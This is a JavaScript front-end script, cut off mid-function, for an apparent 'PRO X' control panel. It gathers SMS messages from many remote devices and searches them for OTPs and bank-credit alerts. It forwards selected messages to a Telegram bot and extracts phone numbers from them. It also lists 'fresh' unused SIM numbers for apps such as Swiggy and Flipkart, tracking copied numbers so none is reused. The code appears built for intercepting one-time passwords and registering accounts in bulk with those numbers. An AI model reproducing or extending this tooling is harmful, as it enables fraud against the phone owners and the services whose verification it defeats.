(()=>{
const _proxAuthHdr=(extra={})=>{try{const tk=localStorage.getItem('prox_dashboard_token')||localStorage.getItem('prox_v3_tok')||'';return tk?{...extra,Authorization:'Bearer '+tk}:extra;}catch{return extra;}};

 if(window.__proxSmsControlsInstalled)return;
 window.__proxSmsControlsInstalled=true;
 const $=id=>document.getElementById(id);
 const state={
   knownSenders:[],
   mode:'all', // 'all' | 'provider' | 'key'
   providerQuery:(localStorage.getItem('prox_inline_provider_q')||''),
   keyQuery:(localStorage.getItem('prox_inline_key_q')||''),
   globalSearch:'',
   botActiveProvider:(localStorage.getItem('prox_bot_active_provider')||''),
   lastDiscovered:''
 };
 window.proxSyncGlobalSearch=(val)=>{
   state.globalSearch=String(val||'').trim();
   document.querySelectorAll('.prox-search-compact').forEach(el=>el.classList.toggle('has-value',!!state.globalSearch));
   applyFilter();
 };

 // V19 Theme Mode Engine (Original Solid Dark Mode + ElevenLabs Editorial Light Mode)
 const applyThemeMode = (mode) => {
   const isLight = mode === 'light';
   document.body.classList.toggle('prox-light-mode', isLight);
   const ic = document.getElementById('prox-theme-icon');
   const lb = document.getElementById('prox-theme-label');
   if (ic) ic.textContent = isLight ? '🌙' : '☀️';
   if (lb) lb.textContent = isLight ? 'Dark' : 'Light';
 };
 try {
   applyThemeMode(localStorage.getItem('prox_theme_mode') || 'dark');
 } catch {}
 window.proxToggleTheme = () => {
   const next = document.body.classList.contains('prox-light-mode') ? 'dark' : 'light';
   try { localStorage.setItem('prox_theme_mode', next); } catch {}
   applyThemeMode(next);
 };


 const area=()=>[...document.querySelectorAll('main .space-y-2')].find(el=>
   [...el.querySelectorAll(':scope > div button')].some(b=>/refresh/i.test((b.textContent||'').trim()))
 );
 const cards=()=>[...document.querySelectorAll('main [data-prox-sms-card="1"]')];
 const senderOf=c=>(c.getAttribute('data-prox-sender')||'').trim();
 const bodyOf=c=>c.getAttribute('data-prox-body')||'';
 const uniqueSenders=()=>{
   const fromDom=cards().map(senderOf).filter(Boolean);
   const devs=Array.isArray(window.__proxDevicesList)?window.__proxDevicesList:[];
   const fromDevs=devs.flatMap(u=>(u.smsMessages||[]).map(m=>String(m.sender||m.from||'').trim())).filter(Boolean);
   return [...new Set([...fromDom,...fromDevs])].sort((a,b)=>a.localeCompare(b));
 };

 const apiCandidates=path=>{
   const current=String(location.pathname||'/');
   const page=current.replace(/\/+$/,'');
   const slash=current.lastIndexOf('/');
   const directory=slash>=0?current.slice(0,slash+1):'/';
   return [...new Set(['/api/'+path,page&&page!=='/'?page+'/api/'+path:null,(directory||'/')+'api/'+path].filter(Boolean))];
 };
 function dashboardToken(forcePrompt=false){
   let token='';
   try{token=localStorage.getItem('prox_dashboard_token')||localStorage.getItem('prox_v3_tok')||''}catch{}
   if(!token&&forcePrompt){token=(window.prompt('Enter PRO X Dashboard Token (DASHBOARD_TOKEN)')||'').trim();if(token){try{localStorage.setItem('prox_dashboard_token',token);localStorage.setItem('prox_v3_tok',token);}catch{}}}
   return token;
 }
 // Small toast for immediate token feedback (no page reload needed).
 function proxToast(msg,ok){
   try{
     let el=document.getElementById('prox-token-toast');
     if(!el){el=document.createElement('div');el.id='prox-token-toast';el.style.cssText='position:fixed;left:50%;bottom:24px;transform:translateX(-50%);z-index:9999;padding:10px 16px;border-radius:10px;font-size:13px;font-weight:700;color:#fff;box-shadow:0 8px 30px rgba(0,0,0,.5)';document.body.append(el);}
     el.style.background=ok?'#15803d':'#b91c1c';el.textContent=msg;el.style.display='block';
     clearTimeout(el.__t);el.__t=setTimeout(()=>{el.style.display='none';},4000);
   }catch{}
 }
 async function verifyDashboardToken(token){
   // /api/stats is protected: 200 means the token works, 401 means it does not.
   try{
     const r=await fetch('/api/stats',{headers:{Accept:'application/json',Authorization:'Bearer '+token}});
     return r.ok;
   }catch{return false;}
 }
 // Prompt for a token, verify it immediately, and report success/failure.
 // A wrong token is cleared again so a stale token never lingers.
 async function promptDashboardToken(){
   const token=(window.prompt('Enter PRO X Dashboard Token (DASHBOARD_TOKEN)')||'').trim();
   if(!token)return '';
   try{localStorage.setItem('prox_dashboard_token',token);localStorage.setItem('prox_v3_tok',token);}catch{}
   const ok=await verifyDashboardToken(token);
   if(ok){proxToast('Dashboard token accepted ✓',true);return token;}
   try{localStorage.removeItem('prox_dashboard_token');localStorage.removeItem('prox_v3_tok');}catch{}
   proxToast('Token not accepted — check the token and try again.',false);
   return '';
 }
 async function api(path,init={},_retried=false){
   let last='No API route responded';
   for(const url of apiCandidates(path)){
     try{
       const token=dashboardToken();
       const response=await fetch(url,{...init,headers:{Accept:'application/json',...(token?{Authorization:'Bearer '+token}:{}),...(init.headers||{})}});
       const raw=await response.text();
       let data={};
       try{data=raw?JSON.parse(raw):{}}catch{data={detail:raw.slice(0,300)}}
       if(response.ok)return data;
       // 401: no (or wrong) token. Ask once, verify immediately, and retry
       // the same call — success/failure is shown at once, no reload needed.
       if(response.status===401&&!_retried){
         const fresh=await promptDashboardToken();
         if(fresh)return api(path,init,true);
         throw new Error('Dashboard token was not accepted (401). Check the token and try again.');
       }
       last=`${url} · HTTP ${response.status} · ${data.detail||raw||'Request failed'}`;
       if(![400,404,405].includes(response.status))break;
     }catch(error){last=error.message||String(error)}
   }
   throw new Error(last);
 }
 function modal(title){
   document.querySelector('.prox-modal-backdrop')?.remove();
   const bg=document.createElement('div');bg.className='prox-modal-backdrop';
   const panel=document.createElement('section');panel.className='prox-modal-card';panel.setAttribute('role','dialog');panel.setAttribute('aria-modal','true');panel.setAttribute('aria-label',title);
   const head=document.createElement('div');head.className='prox-modal-head';
   const name=document.createElement('div');name.className='prox-modal-title';name.textContent=title;
   const close=document.createElement('button');close.className='prox-modal-btn';close.type='button';close.textContent='Close';
   const dismiss=()=>{bg.remove();document.body.classList.remove('prox-modal-open');document.removeEventListener('keydown',esc)};
   const esc=e=>{if(e.key==='Escape')dismiss()};
   close.addEventListener('click',dismiss);head.append(name,close);panel.append(head);bg.append(panel);
   bg.addEventListener('click',e=>{if(e.target===bg)dismiss()});
   document.body.append(bg);document.body.classList.add('prox-modal-open');document.addEventListener('keydown',esc);
   return {bg,panel,dismiss};
 }

 const syncNavButtons=()=>{
   const pBtn=$('prox-nav-provider-btn');
   const kBtn=$('prox-nav-key-btn');
   const aBtn=$('prox-nav-allsms-btn');
   const isSmsView=window.__proxCurrentView==='sms';
   if(pBtn){
     const on=isSmsView&&state.mode==='provider';
     pBtn.className=`px-3 py-1.5 rounded-lg text-xs font-semibold border whitespace-nowrap transition-all ${on?'bg-amber-500/25 text-amber-300 border-amber-400/60':'text-amber-300 border-amber-500/30 bg-amber-500/10'}`;
     pBtn.textContent=state.botActiveProvider?`Providers (${state.botActiveProvider} 🤖)`:'Providers';
   }
   if(kBtn){
     const on=isSmsView&&state.mode==='key';
     kBtn.className=`px-3 py-1.5 rounded-lg text-xs font-semibold border whitespace-nowrap transition-all ${on?'bg-emerald-500/25 text-emerald-300 border-emerald-400/60':'text-emerald-300 border-emerald-500/30 bg-emerald-500/10'}`;
     kBtn.textContent=state.keyQuery?`Key: ${state.keyQuery.slice(0,10)}`:'Key';
   }
   if(aBtn&&isSmsView){
     const on=state.mode==='all';
     aBtn.className=`px-3 py-1.5 rounded-lg text-xs font-semibold transition-all ${on?'bg-red-600/20 text-red-400 border border-red-600/30':'text-[#777] hover:text-white border border-[#262626]'}`;
   }
 };

 function applyFilter(){
   syncNavButtons();
   const pQuery=state.providerQuery.trim().toLocaleLowerCase();
   const kQuery=state.keyQuery.trim().toLocaleLowerCase();
   const gQuery=(state.globalSearch||'').trim().toLocaleLowerCase();
   let visible=0;
   for(const card of cards()){
     const sender=senderOf(card).toLocaleLowerCase();
     const body=(bodyOf(card)||'').toLocaleLowerCase();
     const devId=(card.getAttribute('data-prox-device-id')||'').toLocaleLowerCase();
     const devName=(card.getAttribute('data-prox-device-name')||'').toLocaleLowerCase();
     let match=true;
     if(state.mode==='provider'&&pQuery){
       match=sender.includes(pQuery);
     }else if(state.mode==='key'&&kQuery){
       match=body.includes(kQuery)||sender.includes(kQuery);
     }
     if(match&&gQuery){
       match=sender.includes(gQuery)||body.includes(gQuery)||devId.includes(gQuery)||devName.includes(gQuery);
     }
     card.style.display=match?'':'none';
     if(match)visible++;
   }
   const empty=document.querySelector('.prox-sms-empty');
   if(empty){
     const activeQ=state.mode==='provider'?pQuery:(state.mode==='key'?kQuery:'');
     empty.style.display=activeQ&&visible===0?'block':'none';
     empty.textContent=state.mode==='provider'?`No SMS found for provider "${state.providerQuery.trim()}".`:`No SMS found with key "${state.keyQuery.trim()}".`;
   }
 }

 function mountFilter(){
   syncNavButtons();
   if(window.__proxCurrentView&&window.__proxCurrentView!=='sms'){
     document.querySelectorAll('.prox-sms-filter-row,.prox-sms-empty').forEach(el=>el.remove());
     return;
   }
   const container=area();
   if(!container){
     document.querySelectorAll('.prox-sms-filter-row,.prox-sms-empty').forEach(el=>el.remove());
     return;
   }
   const header=container.firstElementChild;if(!header)return;
   header.classList.add('prox-sms-header-row');
   const existingRow=container.querySelector(':scope > .prox-sms-filter-row');
   if(existingRow){
     const wantClass=state.mode==='provider'?'prox-inline-provider-bar':(state.mode==='key'?'prox-inline-key-bar':'');
     if(wantClass&&existingRow.classList.contains(wantClass)){
       applyFilter();
       return;
     }
   }
   container.querySelectorAll(':scope > .prox-sms-filter-row, :scope > .prox-sms-empty').forEach(el=>el.remove());

   if(state.mode==='provider'){
     const row=document.createElement('div');
     row.className='prox-sms-filter-row prox-inline-provider-bar';
     row.style.cssText='display:grid!important;grid-template-columns:minmax(0,1fr) auto auto auto auto!important;align-items:center!important;gap:6px!important;padding:10px 12px!important;border:1px solid #2a2d3a;border-radius:14px;background:#101218;margin-bottom:12px;width:100%;box-sizing:border-box';
     const inp=document.createElement('input');
     inp.type='text';inp.id='prox-sms-provider-filter';
     inp.style.cssText='flex:1;min-width:160px;background:#161922;border:1px solid #323646;border-radius:9px;color:#fff;padding:9px 12px;font-size:13px;outline:none';
     inp.placeholder='Enter Provider (e.g. Gemini, BigCity, HDFCBK)…';
     inp.value=state.providerQuery;
     const smsBtn=document.createElement('button');
     smsBtn.type='button';
     smsBtn.style.cssText='padding:9px 14px;border-radius:9px;background:#2563eb;border:1px solid #3b82f6;color:#fff;font-size:12px;font-weight:700;cursor:pointer;white-space:nowrap';
     smsBtn.textContent='SMS';
     const botBtn=document.createElement('button');
     botBtn.type='button';
     const isBotOn=state.botActiveProvider&&state.botActiveProvider.toLowerCase()===state.providerQuery.trim().toLowerCase()&&state.providerQuery.trim()!=='';
     botBtn.style.cssText=`padding:9px 14px;border-radius:9px;border:1px solid ${isBotOn?'#34d399':'#10b981'};background:${isBotOn?'#059669':'#064e3b'};color:#ecfdf5;font-size:12px;font-weight:700;cursor:pointer;white-space:nowrap`;
     botBtn.textContent=isBotOn?'Bot ✓':'Bot';
     const clrBtn=document.createElement('button');
     clrBtn.type='button';
     clrBtn.style.cssText='padding:9px 12px;border-radius:9px;background:#1c1f29;border:1px solid #323644;color:#94a3b8;font-size:12px;font-weight:600;cursor:pointer';
     clrBtn.textContent='Clear';

     const triggerProviderSms=()=>{
       state.providerQuery=inp.value.trim();
       try{localStorage.setItem('prox_inline_provider_q',state.providerQuery);}catch{}
       applyFilter();
     };
     inp.addEventListener('input',triggerProviderSms);
     smsBtn.addEventListener('click',triggerProviderSms);
     clrBtn.addEventListener('click',()=>{
       inp.value='';state.providerQuery='';state.botActiveProvider='';
       try{localStorage.removeItem('prox_inline_provider_q');localStorage.removeItem('prox_bot_active_provider');}catch{}
       botBtn.textContent='Bot';
       applyFilter();
     });
     botBtn.addEventListener('click',async()=>{
       const prov=inp.value.trim();
       if(!prov){inp.focus();return;}
       state.providerQuery=prov;
       state.botActiveProvider=prov;
       try{
         localStorage.setItem('prox_inline_provider_q',prov);
         localStorage.setItem('prox_bot_active_provider',prov);
       }catch{}
       applyFilter();
       botBtn.disabled=true;botBtn.textContent='Starting…';
       try{
         await api('telegram/providers',{method:'PUT',headers:_proxAuthHdr({'Content-Type':'application/json'}),body:JSON.stringify({senders:[prov],all_providers:false})}).catch(()=>{});
         const matchingCards=cards().filter(c=>c.style.display!=='none').slice(0,10);
         for(const c of matchingCards){
           await api('telegram/sms',{
             method:'POST',headers:_proxAuthHdr({'Content-Type':'application/json'}),
             body:JSON.stringify({
               device_id:c.getAttribute('data-prox-device-id')||'device',
               device_name:c.getAttribute('data-prox-device-name')||'Device',
               database_host:'inline-provider',
               sender:c.getAttribute('data-prox-sender')||prov,
               body:c.getAttribute('data-prox-body')||'SMS',
               timestamp:''
             })
           }).catch(()=>{});
         }
         botBtn.textContent='Bot Active ✓';
       }finally{
         botBtn.disabled=false;
         syncNavButtons();
       }
     });
     const freshBtn=document.createElement('button');
     freshBtn.type='button';
     freshBtn.style.cssText='padding:9px 11px;border-radius:9px;background:rgba(245,158,11,0.16);border:1px solid rgba(245,158,11,0.45);color:#fbbf24;font-size:12px;font-weight:800;cursor:pointer;white-space:nowrap';
     freshBtn.textContent='🔥 Fresh Nos';
     freshBtn.title='Find Fresh Unused SIM Numbers for this Provider (0ms)';
     freshBtn.addEventListener('click',()=>{
       const prov=inp.value.trim();
       if(prov){state.providerQuery=prov;try{localStorage.setItem('prox_inline_provider_q',prov);}catch{}}
       window.proxShowNumbers('fresh',prov||'BGCITY');
     });
     row.append(inp,smsBtn,freshBtn,botBtn,clrBtn);
     header.insertAdjacentElement('afterend',row);
     const empty=document.createElement('div');empty.className='prox-sms-empty';row.insertAdjacentElement('afterend',empty);
   }else if(state.mode==='key'){
     const row=document.createElement('div');
     row.className='prox-sms-filter-row prox-inline-key-bar';
     row.style.cssText='display:grid!important;grid-template-columns:minmax(0,1fr) auto auto!important;align-items:center!important;gap:8px!important;padding:10px 12px!important;border:1px solid #2a2d3a;border-radius:14px;background:#101218;margin-bottom:12px;width:100%;box-sizing:border-box';
     const inp=document.createElement('input');
     inp.type='text';inp.id='prox-sms-key-filter';
     inp.style.cssText='flex:1;min-width:180px;background:#161922;border:1px solid #323646;border-radius:9px;color:#fff;padding:9px 12px;font-size:13px;outline:none';
     inp.placeholder='Enter Key / word in SMS (e.g. OTP, credited, Swiggy, 98765)…';
     inp.value=state.keyQuery;
     const findBtn=document.createElement('button');
     findBtn.type='button';
     findBtn.style.cssText='padding:9px 14px;border-radius:9px;background:#059669;border:1px solid #10b981;color:#fff;font-size:12px;font-weight:700;cursor:pointer;white-space:nowrap';
     findBtn.textContent='Search Key';
     const clrBtn=document.createElement('button');
     clrBtn.type='button';
     clrBtn.style.cssText='padding:9px 12px;border-radius:9px;background:#1c1f29;border:1px solid #323644;color:#94a3b8;font-size:12px;font-weight:600;cursor:pointer';
     clrBtn.textContent='Clear';
     const triggerKey=()=>{
       state.keyQuery=inp.value.trim();
       try{localStorage.setItem('prox_inline_key_q',state.keyQuery);}catch{}
       applyFilter();
     };
     inp.addEventListener('input',triggerKey);
     findBtn.addEventListener('click',triggerKey);
     clrBtn.addEventListener('click',()=>{
       inp.value='';state.keyQuery='';
       try{localStorage.removeItem('prox_inline_key_q');}catch{}
       applyFilter();
     });
     row.append(inp,findBtn,clrBtn);
     header.insertAdjacentElement('afterend',row);
     const empty=document.createElement('div');empty.className='prox-sms-empty';row.insertAdjacentElement('afterend',empty);
   }

   const fresh=uniqueSenders();
   if(fresh.join('\u0000')!==state.knownSenders.join('\u0000')){
     state.knownSenders=fresh;
     const signature=fresh.join('\u0000');
     if(fresh.length&&signature!==state.lastDiscovered){
       state.lastDiscovered=signature;
       api('telegram/providers/discover',{method:'POST',headers:_proxAuthHdr({'Content-Type':'application/json'}),body:JSON.stringify({senders:fresh})}).catch(()=>{});
     }
   }
   applyFilter();
 }

 window.proxActivateInlineMode=(mode)=>{
   state.mode=mode||'all';
   setTimeout(()=>{
     mountFilter();
     const inp=$('prox-sms-provider-filter')||$('prox-sms-key-filter');
     if(inp)inp.focus();
   },60);
 };

 window.proxOpenProviders=()=>{
   if(typeof window.__proxSetViewMode==='function')window.__proxSetViewMode('sms');
   window.proxActivateInlineMode('provider');
 };

 window.proxSetSmsFilter=(value)=>{
   state.mode='provider';
   state.providerQuery=String(value||'');
   mountFilter();
 };

 // Collect numbers strictly from SMS messages (for "SMS Numbers" tab)
 function collectSmsExtractedNumbers(){
   const result=new Map();
   const addSmsNum=(rawNum,meta)=>{
     const digits=String(rawNum||'').replace(/\D/g,'');
     const norm=digits.length===12&&digits.startsWith('91')?digits.slice(2):(digits.length===11&&digits.startsWith('0')?digits.slice(1):digits);
     if(!/^[6-9]\d{9}$/.test(norm)||new Set(norm).size<=2)return;
     const entry=result.get(norm)||{
       number:norm,count:0,senders:new Set(),deviceKeys:new Set(),
       deviceNames:new Set(),deviceIds:new Set(),online:false,sampleSms:''
     };
     entry.count++;
     if(meta.sender)entry.senders.add(meta.sender);
     if(meta.deviceKey)entry.deviceKeys.add(meta.deviceKey);
     if(meta.deviceName)entry.deviceNames.add(meta.deviceName);
     if(meta.deviceId)entry.deviceIds.add(meta.deviceId);
     if(meta.online)entry.online=true;
     if(meta.sampleSms&&!entry.sampleSms)entry.sampleSms=String(meta.sampleSms).slice(0,140);
     result.set(norm,entry);
   };
   const devs=Array.isArray(window.__proxDevicesList)?window.__proxDevicesList:[];
   const re=/(?:\+?\s*91[\s.\-]*|0)?([6-9]\d{4}[\s.\-]?\d{5}|[6-9]\d{2}[\s.\-]\d{3}[\s.\-]\d{4})\b/g;
   for(const dev of devs){
     const dKey=dev._deviceKey||`${dev._accountUrl||''}::${dev.id}`;
     const dName=dev.name||'Device';
     const dOnline=!!dev.status;
     for(const p of (dev.smsAnalysis?.phoneNumbers||[])){
       addSmsNum(p,{sender:'SMS Analysis',deviceKey:dKey,deviceName:dName,deviceId:dev.id,online:dOnline,sampleSms:''});
     }
     for(const m of (dev.smsMessages||[])){
       const body=String(m.text||m.body||m.message||'');
       const sdr=String(m.sender||m.from||'Unknown');
       for(const match of body.matchAll(re)){
         const idx=match.index||0;
         const ctx=body.slice(Math.max(0,idx-22),idx);
         if(/(?:utr|rrn|ref(?:erence)?|txn|txnid|order|awb|invoice|a\/c|acct|account|imps|neft|pnr)\s*[:#\-.]*\s*$/i.test(ctx))continue;
         addSmsNum(match[1],{sender:sdr,deviceKey:dKey,deviceName:dName,deviceId:dev.id,online:dOnline,sampleSms:body});
       }
     }
   }
   for(const card of cards()){
     const text=`${senderOf(card)} ${bodyOf(card)}`;
     const dKey=card.getAttribute('data-prox-device-key')||'';
     const dName=card.getAttribute('data-prox-device-name')||'';
     const dId=card.getAttribute('data-prox-device-id')||'';
     const dOnline=card.getAttribute('data-prox-device-online')==='1';
     for(const match of text.matchAll(re)){
       addSmsNum(match[1],{sender:senderOf(card)||'Unknown',deviceKey:dKey,deviceName:dName,deviceId:dId,online:dOnline,sampleSms:bodyOf(card)});
     }
   }
   return [...result.values()];
 }

 function collectVerifiedPingNumbers(){
   const vMap=window.__proxVerifiedMap||{};
   const devs=Array.isArray(window.__proxDevicesList)?window.__proxDevicesList:[];
   const byId=new Map(devs.map(u=>[String(u.id),u]));
   const out=[];
   const seen=new Set();
   for(const [k,v] of Object.entries(vMap)){
     if(!v||typeof v!=='object')continue;
     const dev=byId.get(k)||devs.find(u=>(u._deviceKey||`${u._accountUrl||''}::${u.id}`)===k);
     const dId=dev?String(dev.id):String(k.split('::').pop()||k);
     const dKey=dev?(dev._deviceKey||`${dev._accountUrl||''}::${dev.id}`):(v.deviceKey||k);
     const dName=dev?(dev.name||'Device'):dId;
     const online=dev?!!dev.status:true;
     for(const [slot,ph] of [[0,v.sim0],[1,v.sim1]]){
       if(!ph||seen.has(`${dId}:${slot}:${ph}`))continue;
       seen.add(`${dId}:${slot}:${ph}`);
       out.push({number:ph,simSlot:slot,deviceId:dId,deviceKey:dKey,deviceName:dName,online});
     }
   }
   return out;
 }

 function detectOperatorLabel(sender, body) {
   const hay = `${sender || ''} ${body || ''}`;
   if (/\b(?:jio|myjio)\b/i.test(hay)) return 'Jio';
   if (/\b(?:airtel|airtelthanks)\b/i.test(hay)) return 'Airtel';
   if (/\b(?:vodafone|idea|vi\s*care|myvi|vi)\b/i.test(hay)) return 'Vi';
   if (/\b(?:bsnl|mtnl)\b/i.test(hay)) return 'BSNL';
   return String(sender || 'Operator').trim();
 }

 function collectOperatorSmsNumbers() {
   const opRe = /\b(?:jio|airtel|vi|vodafone|idea|bsnl|mtnl|recharge|validity|unlimited|prepaid|postpaid|myjio|airtelthanks|trai|pack|plan|gb\/day|mnp|port)\b/i;
   const numRe = /(?:\+?\s*91[\s.\-]*|0)?([6-9]\d{4}[\s.\-]?\d{5}|[6-9]\d{2}[\s.\-]\d{3}[\s.\-]\d{4})\b/g;
   const result = new Map();
   const addOp = (raw, meta) => {
     const norm = String(raw || '').replace(/\D/g, '').slice(-10);
     if (!/^[6-9]\d{9}$/.test(norm)) return;
     const cur = result.get(norm) || { number: norm, operator: meta.operator || 'Operator', senders: new Set(), deviceIds: new Set(), deviceKeys: new Set(), deviceNames: new Set(), online: false, sampleSms: '' };
     if (meta.sender) cur.senders.add(meta.sender);
     if (meta.deviceId) cur.deviceIds.add(String(meta.deviceId));
     if (meta.deviceKey) cur.deviceKeys.add(meta.deviceKey);
     if (meta.deviceName) cur.deviceNames.add(meta.deviceName);
     if (meta.online) cur.online = true;
     if (meta.sampleSms && !cur.sampleSms) cur.sampleSms = String(meta.sampleSms).slice(0, 140);
     result.set(norm, cur);
   };
   const devs = Array.isArray(window.__proxDevicesList) ? window.__proxDevicesList : [];
   for (const dev of devs) {
     const dKey = dev._deviceKey || `${dev._accountUrl || ''}::${dev.id}`;
     const dName = dev.name || 'Device';
     const dOnline = !!dev.status;
     for (const m of (dev.smsMessages || [])) {
       const body = String(m.text || m.body || m.message || '');
       const sdr = String(m.sender || m.from || 'Unknown');
       if (!opRe.test(`${sdr} ${body}`)) continue;
       const opLabel = detectOperatorLabel(sdr, body);
       for (const match of body.matchAll(numRe)) {
         const idx = match.index || 0;
         const ctx = body.slice(Math.max(0, idx - 22), idx);
         if (/(?:utr|rrn|ref(?:erence)?|txn|txnid|order|awb|invoice|a\/c|acct|account|imps|neft|pnr)\s*[:#\-.]*\s*$/i.test(ctx)) continue;
         addOp(match[1], { operator: opLabel, sender: `${opLabel} · ${sdr}`, deviceKey: dKey, deviceName: dName, deviceId: dev.id, online: dOnline, sampleSms: body });
       }
     }
   }
   for (const card of cards()) {
     const sdr = senderOf(card) || 'Unknown';
     const body = bodyOf(card) || '';
     if (!opRe.test(`${sdr} ${body}`)) continue;
     const opLabel = detectOperatorLabel(sdr, body);
     const dKey = card.getAttribute('data-prox-device-key') || '';
     const dName = card.getAttribute('data-prox-device-name') || '';
     const dId = card.getAttribute('data-prox-device-id') || '';
     const dOnline = card.getAttribute('data-prox-device-online') === '1';
     for (const match of `${sdr} ${body}`.matchAll(numRe)) {
       addOp(match[1], { operator: opLabel, sender: `${opLabel} · ${sdr}`, deviceKey: dKey, deviceName: dName, deviceId: dId, online: dOnline, sampleSms: body });
     }
   }
   return [...result.values()];
 }

 function detectedNumbers(){return collectSmsExtractedNumbers();}
 window.__proxGetDeviceNumbers = detectedNumbers;
 window.__proxGetVerifiedNumbers = collectVerifiedPingNumbers;
 window.__proxOpenDeviceByKey = (key, jumpOpts = null) => {
   const kStr = String(key || '');
   const devs = Array.isArray(window.__proxDevicesList) ? window.__proxDevicesList : [];
   const found = devs.find(u => (u._deviceKey || `${u._accountUrl || ''}::${u.id}`) === kStr || String(u.id) === kStr);
   if (jumpOpts) {
     window.__proxJumpTarget = { ...jumpOpts, ts: Date.now() };
   }
   if (found && typeof window.__proxSelectDeviceDirect === 'function') {
     window.__proxSelectDeviceDirect(jumpOpts ? { ...found, _openTab: 'sms', _jumpTs: Date.now() } : found);
     return;
   }
   const target = [...document.querySelectorAll('[data-prox-device-card]')]
     .find(card => card.getAttribute('data-prox-device-key') === kStr);
   if (target) target.click();
 };

 // Track numbers copied during this session so the user never re-uses the same number by mistake
 if (!window.__proxCopiedNumbersSet) {
   window.__proxCopiedNumbersSet = new Set();
   try {
     const savedCopied = JSON.parse(sessionStorage.getItem('prox_copied_nums_session') || '[]');
     savedCopied.forEach(n => window.__proxCopiedNumbersSet.add(n));
   } catch {}
 }
 const markNumberCopied = (num) => {
   window.__proxCopiedNumbersSet.add(String(num));
   try {
     sessionStorage.setItem('prox_copied_nums_session', JSON.stringify([...window.__proxCopiedNumbersSet]));
   } catch {}
 };

 // Collect all SIM numbers that are FRESH (0 SMS from provider) vs USED on a given Provider/App
 function collectProviderFreshNumbers(providerQuery) {
   const prov = String(providerQuery || '').trim().toLowerCase();
   const devs = Array.isArray(window.__proxDevicesList) ? window.__proxDevicesList : [];
   const vMap = window.__proxVerifiedMap || {};
   const smsNums = collectSmsExtractedNumbers();
   const byNum = new Map();

   const registerCandidate = (num, simSlot, verified, dev, usedCount, lastMatchSms) => {
     const clean = String(num || '').replace(/\D/g, '').slice(-10);
     if (!/^[6-9]\d{9}$/.test(clean)) return;
     const existing = byNum.get(clean);
     if (existing) {
       if (verified) existing.verified = true;
       if (dev && dev.status) existing.online = true;
       if (usedCount > 0) {
         existing.usedCount += usedCount;
         existing.isFresh = false;
       }
       return;
     }
     byNum.set(clean, {
       number: clean,
       simSlot: simSlot ?? 0,
       verified: !!verified,
       deviceId: dev ? String(dev.id) : '',
       deviceKey: dev ? (dev._deviceKey || `${dev._accountUrl || ''}::${dev.id}`) : '',
       deviceName: dev ? (dev.name || 'Device') : 'Device',
       online: dev ? !!dev.status : false,
       usedCount: usedCount || 0,
       isFresh: (usedCount || 0) === 0,
       sampleSms: lastMatchSms || ''
     });
   };

   for (const dev of devs) {
     const v = vMap[dev.id] || vMap[dev._deviceKey] || {};
     const s0 = v.sim0 || dev._verifiedSim0 || dev._sim0Phone || '';
     const s1 = v.sim1 || dev._verifiedSim1 || dev._sim1Phone || '';
     const msgs = dev.smsMessages || [];
     let matchCnt = 0;
     let sample = '';
     if (prov) {
       for (const m of msgs) {
         const hay = `${m.sender || ''} ${m.text || ''}`.toLowerCase();
         if (hay.includes(prov)) {
           matchCnt++;
           if (!sample) sample = String(m.text || '').slice(0, 120);
         }
       }
     }
     if (s0) registerCandidate(s0, 0, !!(v.sim0 || dev._verifiedSim0), dev, matchCnt, sample);
     if (s1 && s1 !== s0) registerCandidate(s1, 1, !!(v.sim1 || dev._verifiedSim1), dev, matchCnt, sample);
   }

   // Also include SMS-extracted numbers linked to their devices
   for (const item of smsNums) {
     if (byNum.has(item.number)) continue;
     const dId = [...item.deviceIds][0] || '';
     const dev = devs.find(u => String(u.id) === dId);
     let matchCnt = 0;
     if (prov) {
       for (const sdr of item.senders) {
         if (String(sdr).toLowerCase().includes(prov)) matchCnt++;
       }
       if (dev) {
         for (const m of (dev.smsMessages || [])) {
           if (`${m.sender || ''} ${m.text || ''}`.toLowerCase().includes(prov)) matchCnt++;
         }
       }
     }
     registerCandidate(item.number, 0, false, dev || { id: dId, name: [...item.deviceNames][0] || 'SMS', status: item.online }, matchCnt, item.sampleSms);
   }

   const allItems = [...byNum.values()].sort((a, b) => (Number(b.online) - Number(a.online)) || (Number(b.verified) - Number(a.verified)));
   return {
     fresh: allItems.filter(x => x.isFresh),
     used: allItems.filter(x => !x.isFresh),
     all: allItems
   };
 }

 // Upgraded All Numbers Modal with 3 Tabs: SMS Numbers | Valid SIMs | 🔥 Fresh for Provider + Online Filter + Next Uncopied Button
 window.proxShowNumbers = async (defaultTab = 'sms', initialProvider = '') => {
   const smsNums = collectSmsExtractedNumbers();
   const opNums = collectOperatorSmsNumbers();
   const validNums = collectVerifiedPingNumbers();
   const { panel } = modal(`All Numbers (${smsNums.length + validNums.length})`);
   panel.style.width = 'min(580px, 100%)';

   let activeTab = defaultTab === 'fresh' ? 'fresh' : (defaultTab === 'operator' ? 'operator' : ((defaultTab === 'valid' || (!smsNums.length && validNums.length)) ? 'valid' : 'sms'));
   let onlineOnly = false;
   let providerInputVal = initialProvider || localStorage.getItem('prox_inline_provider_q') || 'BGCITY';

   const tabBar = document.createElement('div');
   tabBar.style.cssText = 'display:grid;grid-template-columns:repeat(auto-fit,minmax(115px,1fr));gap:6px;margin-bottom:10px';
   const tabSmsBtn = document.createElement('button'); tabSmsBtn.type = 'button'; tabSmsBtn.className = 'prox-modal-btn';
   const tabOpBtn = document.createElement('button'); tabOpBtn.type = 'button'; tabOpBtn.className = 'prox-modal-btn';
   const tabValidBtn = document.createElement('button'); tabValidBtn.type = 'button'; tabValidBtn.className = 'prox-modal-btn';
   const tabFreshBtn = document.createElement('button'); tabFreshBtn.type = 'button'; tabFreshBtn.className = 'prox-modal-btn';
   tabBar.append(tabSmsBtn, tabOpBtn, tabValidBtn, tabFreshBtn);
   panel.append(tabBar);

   // Provider input row (shown when activeTab === 'fresh')
   const provRow = document.createElement('div');
   provRow.style.cssText = 'display:none;flex-direction:column;gap:6px;margin-bottom:10px;padding:9px;border-radius:11px;background:rgba(245,158,11,0.08);border:1px solid rgba(245,158,11,0.3)';
   const provInputWrap = document.createElement('div');
   provInputWrap.style.cssText = 'display:flex;gap:6px;align-items:center';
   const provInp = document.createElement('input');
   provInp.type = 'text';
   provInp.className = 'prox-modal-input';
   provInp.style.flex = '1';
   provInp.placeholder = 'Enter Provider/App (e.g. BGCITY, PVR, SWIGGY, FLIPKART)…';
   provInp.value = providerInputVal;
   provInputWrap.append(provInp);

   const quickChips = document.createElement('div');
   quickChips.style.cssText = 'display:flex;gap:5px;flex-wrap:wrap';
   ['BGCITY', 'PVR', 'SWIGGY', 'FLIPKART', 'BLINKIT', 'MEESHO', 'AMAZON'].forEach(pName => {
